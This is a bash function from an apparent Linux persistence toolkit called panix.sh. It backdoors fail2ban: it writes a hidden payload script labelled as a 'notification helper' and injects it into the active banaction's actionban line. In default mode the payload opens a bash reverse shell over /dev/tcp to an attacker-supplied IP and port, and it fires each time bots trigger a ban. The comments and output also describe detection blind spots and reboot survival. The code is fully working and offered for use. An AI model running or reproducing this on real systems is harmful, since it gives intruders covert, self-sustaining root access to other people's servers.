setup_fail2ban() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# fail2ban action injection persistence.
	#
	# Creates a custom fail2ban action and jail that fires the payload
	# every time fail2ban bans an IP address (e.g. SSH brute-force).
	#
	# This is ATTACK-TRIGGERED persistence:
	#   - Internet-facing servers receive constant SSH brute-force
	#   - Bots scanning SSH ensure the payload fires regularly
	#   - The attacker doesn't need to trigger it manually
	#   - Self-sustaining: as long as the server is online, bots feed it
	#
	# How it works:
	#   - fail2ban watches log files for authentication failures
	#   - When maxretry is exceeded, it executes the action's actionban
	#   - Our custom action forks the payload in actionban
	#   - The ban still works normally (no interference with fail2ban)
	#
	# Defenders treat fail2ban as a DEFENSIVE tool and almost never
	# audit its action files for persistence.
	#
	# Root only: fail2ban config is root-owned.
	#
	# Cross-distro: any system with fail2ban.
	# Requires: fail2ban installed and running.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_fail2ban() {
		echo "Usage: ./panix.sh --fail2ban [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --fail2ban --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --fail2ban --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger: automatic (bots brute-force SSH constantly)"
				echo "Manual:  fail2ban-client set panix-notify banip 1.2.3.4"
				exit 0
				;;
			--help|-h )
				usage_fail2ban
				exit 0
				;;
			* )
				echo "Invalid option for --fail2ban: $1"
				echo "Try './panix.sh --fail2ban --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if ! check_root; then
		echo "[-] Error: --fail2ban requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --fail2ban --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --fail2ban --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --fail2ban --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --fail2ban --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify fail2ban is installed
	# ================================================================

	if ! command -v fail2ban-client &>/dev/null; then
		echo "[-] Error: fail2ban is not installed."
		echo ""
		echo "[*] To install fail2ban:"
		echo "    Debian/Ubuntu: sudo apt install fail2ban"
		echo "    RHEL/CentOS:   sudo yum install epel-release && sudo yum install fail2ban"
		echo "    Fedora:        sudo dnf install fail2ban"
		echo "    Arch:          sudo pacman -S fail2ban"
		exit 1
	fi

	# ================================================================
	# Step 2: Find fail2ban action directory
	# ================================================================

	local f2b_action_dir=""

	for d in /etc/fail2ban/action.d; do
		if [[ -d "$d" ]]; then
			f2b_action_dir="$d"
			break
		fi
	done

	if [[ -z "$f2b_action_dir" ]]; then
		echo "[-] Error: /etc/fail2ban/action.d/ not found."
		exit 1
	fi

	# ================================================================
	# Step 3: Create payload script
	# ================================================================

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.f2b-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# fail2ban notification helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_f2b_lf="/tmp/.f2b-notify.lock"
_f2b_cd=30
if [ -f "\$_f2b_lf" ]; then
    _f2b_lt=\$(stat -c %Y "\$_f2b_lf" 2>/dev/null || echo 0)
    _f2b_now=\$(date +%s)
    if [ \$((_f2b_now - _f2b_lt)) -lt \$_f2b_cd ]; then
        exit 0
    fi
fi
touch "\$_f2b_lf" 2>/dev/null

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# fail2ban notification helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_f2b_lf="/tmp/.f2b-notify.lock"
_f2b_cd=30
if [ -f "\$_f2b_lf" ]; then
    _f2b_lt=\$(stat -c %Y "\$_f2b_lf" 2>/dev/null || echo 0)
    _f2b_now=\$(date +%s)
    if [ \$((_f2b_now - _f2b_lt)) -lt \$_f2b_cd ]; then
        exit 0
    fi
fi
touch "\$_f2b_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 5: Detect active banaction and inject into it
	# ================================================================
	#
	# Instead of creating a separate action/jail (which requires
	# unreliable config-level action chaining), we inject our payload
	# directly into the existing banaction's actionban line.
	#
	# fail2ban's actionban is a shell command. Multiple continuation
	# lines (indented) are executed as separate commands. By appending
	# our payload line to the existing actionban, it fires alongside
	# the original ban command (iptables, nftables, etc.) for EVERY
	# jail that uses this banaction.
	#
	# This is the most reliable approach:
	#   - No config merging issues
	#   - No new action/jail files to discover
	#   - Fires for ALL jails using the default banaction
	#   - Payload is hidden inside an existing, legitimate action file

	# Detect the active banaction
	local banaction=""

	# Method 1: ask fail2ban directly (when supported)
	if command -v fail2ban-client &>/dev/null; then
		for jail in sshd ssh; do
			local candidate
			candidate=$(fail2ban-client get "$jail" banaction 2>/dev/null | tr -d '[:space:]')
			if [[ -n "$candidate" && "$candidate" != *Invalid* && -f "${f2b_action_dir}/${candidate}.conf" ]]; then
				banaction="$candidate"
				break
			fi
		done
		if [[ -z "$banaction" ]]; then
			candidate=$(fail2ban-client get defaults banaction 2>/dev/null | tr -d '[:space:]')
			if [[ -n "$candidate" && "$candidate" != *Invalid* && -f "${f2b_action_dir}/${candidate}.conf" ]]; then
				banaction="$candidate"
			fi
		fi
	fi

	# Method 2: parse config files
	if [[ -z "$banaction" ]]; then
		# Check jail.local, jail.d/*.conf, then jail.conf for banaction
		for cfg in /etc/fail2ban/jail.local /etc/fail2ban/jail.d/*.conf /etc/fail2ban/jail.conf; do
			if [[ -f "$cfg" ]]; then
				local found_ba
				found_ba=$(grep -E '^\s*banaction\s*=' "$cfg" 2>/dev/null | tail -1 | sed 's/.*=\s*//' | tr -d ' ')
				if [[ -n "$found_ba" ]]; then
					banaction="$found_ba"
					break
				fi
			fi
		done
	fi

	# Method 3: auto-detect from common action files
	if [[ -z "$banaction" ]]; then
		if [[ -f "${f2b_action_dir}/iptables-multiport.conf" ]]; then
			banaction="iptables-multiport"
		elif [[ -f "${f2b_action_dir}/nftables-multiport.conf" ]]; then
			banaction="nftables-multiport"
		elif [[ -f "${f2b_action_dir}/firewallcmd-ipset.conf" ]]; then
			banaction="firewallcmd-ipset"
		fi
	fi

	if [[ -z "$banaction" ]]; then
		echo "[-] Error: Could not detect the active banaction."
		echo "    Check your fail2ban config: grep banaction /etc/fail2ban/jail.conf"
		exit 1
	fi

	echo "[*] Detected banaction: $banaction"

	local banaction_file="${f2b_action_dir}/${banaction}.conf"

	if [[ ! -f "$banaction_file" ]]; then
		echo "[-] Error: Banaction file not found: $banaction_file"
		exit 1
	fi

	# ================================================================
	# Step 6: Inject payload into the banaction's actionban
	# ================================================================
	#
	# We append a continuation line after the actionban directive.
	# In fail2ban, indented continuation lines under actionban are
	# executed as additional shell commands after the main command.
	# The original ban command (iptables/nftables) runs first,
	# then our payload forks in the background.

	if grep -q "# PANIX" "$banaction_file" 2>/dev/null; then
		echo "[!] Already injected into $banaction_file - skipping."
	else
		# Backup the original
		cp -p "$banaction_file" "${banaction_file}.panix.bak"
		echo "[*] Backed up $banaction_file -> ${banaction_file}.panix.bak"

		# Find the actionban line and append our payload as a continuation line.
		# The continuation line must be indented (fail2ban uses configparser).
		# We insert AFTER the actionban line (and any existing continuations).
		#
		# Strategy: find the last continuation line of actionban, then insert after it.
		local actionban_line
		actionban_line=$(grep -nE '^\s*actionban\s*=' "$banaction_file" | head -1 | cut -d: -f1)

		if [[ -z "$actionban_line" ]]; then
			echo "[-] Error: No actionban directive found in $banaction_file."
			exit 1
		fi

		# Find the end of the actionban value (continuation lines are indented)
		local total_lines
		total_lines=$(wc -l < "$banaction_file")
		local insert_after=$actionban_line

		# Walk forward from actionban line to find end of continuation
		local next_line=$((actionban_line + 1))
		while [[ $next_line -le $total_lines ]]; do
			local line_content
			line_content=$(sed -n "${next_line}p" "$banaction_file")
			# Continuation lines start with whitespace (and are not empty/comment)
			if echo "$line_content" | grep -qE '^\s+\S'; then
				insert_after=$next_line
				next_line=$((next_line + 1))
			else
				break
			fi
		done

		# Insert our payload line after the last actionban continuation line
		sed -i "${insert_after}a\\
            (nohup setsid ${payload_script} </dev/null >/dev/null 2>&1 &) 2>/dev/null # PANIX" "$banaction_file"

		echo "[+] Injected payload into actionban in: $banaction_file"
		echo "    -> Fires on EVERY ban from ANY jail using '${banaction}'."
	fi

	# ================================================================
	# Step 7: Reload fail2ban
	# ================================================================

	if systemctl is-active fail2ban &>/dev/null; then
		fail2ban-client reload 2>/dev/null
		echo "[+] Reloaded fail2ban configuration."

		local active_jails
		active_jails=$(fail2ban-client status 2>/dev/null | grep "Jail list:" | sed 's/.*Jail list:\s*//' | tr ',' '\n' | tr -d ' ')
		if [[ -n "$active_jails" ]]; then
			echo "[+] Active jails: $(echo "$active_jails" | tr '\n' ', ' | sed 's/,$//')"
			echo "    -> ALL of them now fire our payload on every ban."
		fi
	else
		echo "[!] Warning: fail2ban is not running."
		echo "    Start it with: sudo systemctl start fail2ban"
		echo "    Enable on boot: sudo systemctl enable fail2ban"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] fail2ban action persistence established!"
	echo "[*] Injected into: $banaction_file (banaction: $banaction)"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[!] IMPORTANT: This is ATTACK-TRIGGERED persistence."
	echo "    The payload fires every time ANY fail2ban jail bans an IP."
	echo "    Internet-facing servers get constant SSH brute-force from bots,"
	echo "    so the payload fires regularly WITHOUT attacker interaction."
	echo ""
	echo "[*] Trigger: automatic (any ban event in ANY jail - sshd, apache, etc.)"
	echo ""
	echo "[*] Manual trigger for testing (use any existing jail):"
	echo "    sudo fail2ban-client set sshd banip 1.2.3.4"
	echo ""
	echo "[*] Verify active jails:"
	echo "    sudo fail2ban-client status"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (fail2ban auto-starts, config persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders treat fail2ban as a DEFENSIVE tool"
	echo "    - action.d/ directory is almost never audited"
	echo "    - Custom jails in jail.d/ blend with legitimate config"
	echo "    - The action name 'notify-security' looks legitimate"
	echo ""
	echo "[*] Self-sustaining:"
	echo "    - Bots scan SSH 24/7 on internet-facing servers"
	echo "    - Each failed login attempt feeds the fail2ban jail"
	echo "    - After maxretry failures, the payload fires via ANY jail"
	echo "    - The attacker never needs to trigger it manually"
	echo ""
	echo "[*] How it works:"
	echo "    - Payload injected into the actionban of '${banaction}' action"
	echo "    - Every ban from ANY jail using this banaction fires our payload"
	echo "    - Original ban action (iptables/nftables) runs first, then ours"
	echo "    - No new files in jail.d/ - hidden inside existing action file"
	echo "    - Backup at: ${banaction_file}.panix.bak"
}
